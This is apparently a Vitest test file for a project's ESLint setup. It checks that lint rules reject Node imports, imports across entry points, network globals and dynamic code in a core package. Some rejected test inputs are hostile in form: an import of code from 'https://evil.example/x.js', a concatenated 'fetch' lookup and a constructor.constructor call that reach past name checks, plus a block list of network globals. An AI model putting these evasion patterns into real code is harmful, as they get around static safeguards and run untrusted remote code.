/**
 * 13-repo.md / roadmap stage 0: the linter rejects a Node import in core and an import
 * between entry points; 09-extensibility.md: a feature part from a foreign entry point.
 * Each case lints a virtual file at the given path with the repository's ESLint config.
 */
import { fileURLToPath } from "node:url";
import { ESLint } from "eslint";
import { describe, expect, it } from "vitest";

const root = fileURLToPath(new URL("../../../../", import.meta.url));
const eslint = new ESLint({ cwd: root });

/** Rules that guard the dependency, isomorphism, network and dynamic-code boundaries. */
const GUARDS = new Set([
  "no-restricted-imports",
  "no-restricted-globals",
  "no-restricted-properties",
  "no-restricted-syntax",
  "no-eval",
  "no-new-func",
  "no-implied-eval",
]);

async function restrictedMessages(filePath: string, code: string): Promise<string[]> {
  const [result] = await eslint.lintText(code, { filePath: `${root}${filePath}` });
  return (result?.messages ?? [])
    .filter((m) => m.ruleId !== null && GUARDS.has(m.ruleId))
    .map((m) => m.ruleId ?? "");
}

const NETWORK = [
  "fetch",
  "XMLHttpRequest",
  "WebSocket",
  "EventSource",
  "importScripts",
  "navigator",
  "Worker",
  "SharedWorker",
  "WebTransport",
  "RTCPeerConnection",
];
const SVELTE_FILE = "apps/preview/src/x.svelte";
const svelte = (script: string) => `<script lang="ts">\n${script}\n</script>\n<p>x</p>\n`;

const rejected: [string, string, string][] = [
  [
    "Node module with node: prefix in core",
    "packages/core/src/validate.ts",
    'import { readFileSync } from "node:fs";\nexport const x = readFileSync;\n',
  ],
  [
    "bare Node module in core",
    "packages/core/src/schema/x.ts",
    'import path from "path";\nexport const x = path;\n',
  ],
  [
    "buffer module in core",
    "packages/core/src/assets/x.ts",
    'import { Buffer } from "buffer";\nexport const x = Buffer;\n',
  ],
  ["Buffer global in core", "packages/core/src/assets/x.ts", "export const x = Buffer.from([]);\n"],
  ["process global in core", "packages/core/src/render/x.ts", "export const x = process.env;\n"],
  [
    "render importing export",
    "packages/core/src/render/x.ts",
    'import { EXPORTERS } from "../export/registry.ts";\nexport const x = EXPORTERS;\n',
  ],
  [
    "import importing render",
    "packages/core/src/import/x.ts",
    'export { RENDERERS } from "../render/registry.ts";\n',
  ],
  [
    "semantic importing import",
    "packages/core/src/semantic/x.ts",
    'import { IMPORTERS } from "../import/registry.ts";\nexport const x = IMPORTERS;\n',
  ],
  [
    "bundle importing export",
    "packages/core/src/bundle/x.ts",
    'import type { ExportContext } from "../export/contract.ts";\nexport type X = ExportContext;\n',
  ],
  [
    "root module importing an entry point",
    "packages/core/src/validate.ts",
    'import { RENDERERS } from "./render/registry.ts";\nexport const x = RENDERERS;\n',
  ],
  [
    "root module importing internal/xml",
    "packages/core/src/normalize.ts",
    'import { parseXml } from "./internal/xml/index.ts";\nexport const x = parseXml;\n',
  ],
  [
    "render importing a feature export part",
    "packages/core/src/render/x.ts",
    'import { a } from "../features/shape/export.ts";\nexport const x = a;\n',
  ],
  [
    "root importing a feature import part",
    "packages/core/src/features/index.ts",
    'import { a } from "./shape/import.ts";\nexport const x = a;\n',
  ],
  [
    "feature part importing a sibling part",
    "packages/core/src/features/shape/render.ts",
    'import { a } from "./export.ts";\nexport const x = a;\n',
  ],
  [
    "fflate outside internal/zip",
    "packages/core/src/bundle/x.ts",
    'import { Inflate } from "fflate";\nexport const x = Inflate;\n',
  ],
  [
    "sax outside internal/xml",
    "packages/core/src/import/x.ts",
    'import sax from "sax";\nexport const x = sax;\n',
  ],
  [
    "fflate archive API inside internal/zip",
    "packages/core/src/internal/zip/x.ts",
    'import { unzipSync } from "fflate";\nexport const x = unzipSync;\n',
  ],
  [
    "render common code importing a feature render part (CR9)",
    "packages/core/src/render/render_slide.ts",
    'import { IMAGE_PLACEHOLDER } from "../features/image/render.ts";\nexport const x = IMAGE_PLACEHOLDER;\n',
  ],
  [
    "feature render part importing render internals (CR9)",
    "packages/core/src/features/shape/render.ts",
    'import { escapeHtml } from "../../render/html.ts";\nexport const x = escapeHtml;\n',
  ],
  ...[
    "Unzip",
    "UnzipInflate",
    "AsyncUnzipInflate",
    "Zip",
    "ZipDeflate",
    "AsyncZipDeflate",
    "ZipPassThrough",
    "unzip",
    "unzipSync",
    "zip",
    "zipSync",
  ].map((name): [string, string, string] => [
    `S-L5: fflate archive API ${name} inside internal/zip`,
    "packages/core/src/internal/zip/x.ts",
    `import { ${name} } from "fflate";\nexport const x = ${name};\n`,
  ]),
  [
    "S-L5: fflate namespace import inside internal/zip",
    "packages/core/src/internal/zip/x.ts",
    'import * as fflate from "fflate";\nexport const x = fflate;\n',
  ],
  [
    "S-L5: fflate re-export of everything inside internal/zip",
    "packages/core/src/internal/zip/x.ts",
    'export * from "fflate";\n',
  ],
  ...NETWORK.map((name): [string, string, string] => [
    `S-L5: ${name} global in core`,
    "packages/core/src/assets/x.ts",
    `export const x = typeof ${name};\n`,
  ]),
  ...NETWORK.map((name): [string, string, string] => [
    `S-L5: globalThis.${name} in core`,
    "packages/core/src/assets/x.ts",
    `export const x = globalThis.${name};\n`,
  ]),
  [
    "F1: z.record in core",
    "packages/core/src/schema/x.ts",
    'import { z } from "zod";\nexport const x = z.record(z.string(), z.number());\n',
  ],
  ["D5: eval in core", "packages/core/src/render/x.ts", 'export const x = eval("1");\n'],
  [
    "D5: indirect eval in core",
    "packages/core/src/render/x.ts",
    'export const x = globalThis.eval("1");\n',
  ],
  [
    "D5: new Function in core",
    "packages/core/src/render/x.ts",
    'export const x = new Function("return 1");\n',
  ],
  [
    "D5: setTimeout with a string in core",
    "packages/core/src/render/x.ts",
    'export const x = setTimeout("1", 0);\n',
  ],
  [
    "app importing core internals",
    "apps/preview/src/x.ts",
    'import { validate } from "lilideck/src/validate.ts";\nexport const x = validate;\n',
  ],
  [
    "C5: svelte component importing core internals",
    SVELTE_FILE,
    svelte('import { validate } from "lilideck/src/validate.ts";\nconst x = validate;'),
  ],
  [
    "C5: svelte component importing the core by path",
    SVELTE_FILE,
    svelte(
      'import { validate } from "../../../../packages/core/src/validate.ts";\nconst x = validate;',
    ),
  ],
  [
    "S2: feature export part importing export internals",
    "packages/core/src/features/shape/export.ts",
    'import { solidFill } from "../../export/drawingml.ts";\nexport const x = solidFill;\n',
  ],
  [
    "S2: feature export part importing export slide code",
    "packages/core/src/features/image/export.ts",
    'import { exportSlide } from "../../export/slide.ts";\nexport const x = exportSlide;\n',
  ],
  [
    "N4: dynamic import of a package",
    "packages/core/src/bundle/x.ts",
    'export const x = await import("fflate");\n',
  ],
  [
    "N4: dynamic import of a URL",
    "packages/core/src/assets/x.ts",
    'export const x = await import("https://evil.example/x.js");\n',
  ],
  [
    "N4: dynamic import of a Node module",
    "packages/core/src/assets/x.ts",
    'export const x = await import("node:fs");\n',
  ],
  [
    "N4: z.partialRecord",
    "packages/core/src/schema/x.ts",
    'import { z } from "zod";\nexport const x = z.partialRecord(z.string(), z.number());\n',
  ],
  [
    "N4: z.looseRecord",
    "packages/core/src/schema/x.ts",
    'import { z } from "zod";\nexport const x = z.looseRecord(z.string(), z.number());\n',
  ],
  [
    "N4: z['record']",
    "packages/core/src/schema/x.ts",
    'import { z } from "zod";\nexport const x = z["record"](z.string(), z.number());\n',
  ],
  [
    "N4: z.record taken as a value",
    "packages/core/src/schema/x.ts",
    'import { z } from "zod";\nexport const x = z.record;\n',
  ],
  ...["record", "partialRecord", "looseRecord"].map((name): [string, string, string] => [
    `N4: named import ${name} from zod`,
    "packages/core/src/schema/x.ts",
    `import { ${name} } from "zod";\nexport const x = ${name};\n`,
  ]),
  [
    "N4: named import record from zod/v4",
    "packages/core/src/schema/x.ts",
    'import { record } from "zod/v4";\nexport const x = record;\n',
  ],
  [
    "N4: re-export of record from zod",
    "packages/core/src/schema/x.ts",
    'export { record } from "zod";\n',
  ],
  [
    "N4: zod namespace import under another name",
    "packages/core/src/schema/x.ts",
    'import * as zod from "zod";\nexport const x = zod.string();\n',
  ],
  [
    "N4: z imported under another name",
    "packages/core/src/schema/x.ts",
    'import { z as zz } from "zod";\nexport const x = zz.string();\n',
  ],
  [
    "N4: alias of globalThis",
    "packages/core/src/assets/x.ts",
    'const g = globalThis;\nexport const x = () => g.fetch("https://e");\n',
  ],
  [
    "N4: destructuring from globalThis",
    "packages/core/src/assets/x.ts",
    "export const { navigator: nav } = globalThis;\n",
  ],
  [
    "N4: computed property of globalThis",
    "packages/core/src/assets/x.ts",
    'const name = "fet" + "ch";\nexport const x = () => globalThis[name]("https://e");\n',
  ],
  ...NETWORK.flatMap((name) =>
    ["self", "window"].map((object): [string, string, string] => [
      `N4: ${object}.${name} in core`,
      "packages/core/src/assets/x.ts",
      `export const x = ${object}.${name};\n`,
    ]),
  ),
  [
    "N4: globalThis['navigator'] in core",
    "packages/core/src/assets/x.ts",
    'export const x = globalThis["navigator"];\n',
  ],
  [
    "N4: constructor.constructor reaching Function",
    "packages/core/src/assets/x.ts",
    'export const x = () => [].constructor.constructor("return 1")();\n',
  ],
  [
    "N1: push with a spread argument",
    "packages/core/src/diagnostics/x.ts",
    "export const add = (a: number[], b: number[]) => a.push(...b);\n",
  ],
  [
    "N1: Math.max with a spread argument",
    "packages/core/src/semantic/x.ts",
    "export const top = (a: number[]) => Math.max(...a);\n",
  ],
  [
    "N1: String.fromCharCode with a spread argument",
    "packages/core/src/assets/x.ts",
    "export const str = (a: Uint8Array) => String.fromCharCode(...a);\n",
  ],
  [
    "N1: Function.prototype.apply with an array",
    "packages/core/src/assets/x.ts",
    "export const top = (a: number[]) => Math.max.apply(null, a);\n",
  ],
];

const allowed: [string, string, string][] = [
  [
    "feature render part importing its schema",
    "packages/core/src/features/shape/render.ts",
    'import type { ShapeElement } from "./schema.ts";\nexport type X = ShapeElement;\n',
  ],
  [
    "import entry point importing internal/xml and a feature import part",
    "packages/core/src/import/x.ts",
    'import { parseXml } from "../internal/xml/index.ts";\nimport { a } from "../features/shape/import.ts";\nexport const x = [parseXml, a];\n',
  ],
  [
    "export registry importing a feature export part",
    "packages/core/src/export/registry.ts",
    'import { a } from "../features/shape/export.ts";\nexport const x = a;\n',
  ],
  [
    "fflate inflate stream inside internal/zip",
    "packages/core/src/internal/zip/x.ts",
    'import { Inflate } from "fflate";\nexport const x = Inflate;\n',
  ],
  [
    "sax inside internal/xml",
    "packages/core/src/internal/xml/x.ts",
    'import sax from "sax";\nexport const x = sax;\n',
  ],
  [
    "render registry importing a feature render part",
    "packages/core/src/render/registry.ts",
    'import { a } from "../features/shape/render.ts";\nexport const x = a;\n',
  ],
  [
    "feature render part importing render/contract.ts",
    "packages/core/src/features/shape/render.ts",
    'import type { Html } from "../../render/contract.ts";\nexport type X = Html;\n',
  ],
  [
    "feature render part importing render/read.ts",
    "packages/core/src/features/shape/render.ts",
    'import { finite } from "../../render/read.ts";\nexport const x = finite;\n',
  ],
  [
    "fflate deflate stream inside internal/zip",
    "packages/core/src/internal/zip/x.ts",
    'import { Deflate, deflateSync, inflateSync } from "fflate";\nexport const x = [Deflate, deflateSync, inflateSync];\n',
  ],
  [
    "F1: z.record inside safe_record.ts",
    "packages/core/src/schema/safe_record.ts",
    'import { z } from "zod";\nexport const x = z.record(z.string(), z.number());\n',
  ],
  [
    "a local named fetch is not the global",
    "packages/core/src/assets/x.ts",
    "const fetch = (a: number) => a;\nexport const x = fetch(1);\n",
  ],
  [
    "app importing a public entry point",
    "apps/preview/src/x.ts",
    'import { renderSlide } from "lilideck/render";\nexport const x = renderSlide;\n',
  ],
  [
    "C5: svelte component importing a public entry point",
    SVELTE_FILE,
    svelte('import { renderSlide } from "lilideck/render";\nconst x = renderSlide;'),
  ],
  [
    "C5: svelte component with runes and DOM types",
    SVELTE_FILE,
    svelte("let count = $state(0);\nconst onClick = (e: MouseEvent) => (count += e.detail);"),
  ],
  [
    "S2: feature export part importing export/contract.ts",
    "packages/core/src/features/shape/export.ts",
    'import { solidFill, type ExportContext } from "../../export/contract.ts";\nexport const x = [solidFill, undefined as unknown as ExportContext];\n',
  ],
  [
    "S2: the export registry importing a feature export part",
    "packages/core/src/export/registry.ts",
    'import { a } from "../features/image/export.ts";\nexport const x = a;\n',
  ],
  [
    "N4: record from zod inside safe_record.ts",
    "packages/core/src/schema/safe_record.ts",
    'import { record, z } from "zod";\nexport const x = [record, z.partialRecord(z.string(), z.number())];\n',
  ],
  [
    "N4: a global used through a member of globalThis that is not a door",
    "packages/core/src/assets/x.ts",
    'export const x = [globalThis.structuredClone, globalThis["crypto"]];\n',
  ],
  [
    "N4: a local named navigator is not the global",
    "packages/core/src/assets/x.ts",
    "const navigator = (a: number) => a;\nexport const x = navigator(1);\n",
  ],
  [
    "N4: a property named self or window of another object",
    "packages/core/src/assets/x.ts",
    "export const x = (o: { self: number; window: number }) => o.self + o.window;\n",
  ],
  [
    "N1: push of single values and concat",
    "packages/core/src/diagnostics/x.ts",
    "export const add = (a: number[], b: number[]) => { for (const v of b) a.push(v); return a.concat(b); };\n",
  ],
];

describe("13: dependency and isomorphism rules", () => {
  it.each(rejected)("13: linter rejects %s", async (_name, file, code) => {
    expect((await restrictedMessages(file, code)).length).toBeGreaterThan(0);
  });

  it.each(allowed)("13: linter allows %s", async (_name, file, code) => {
    expect(await restrictedMessages(file, code)).toEqual([]);
  });
});
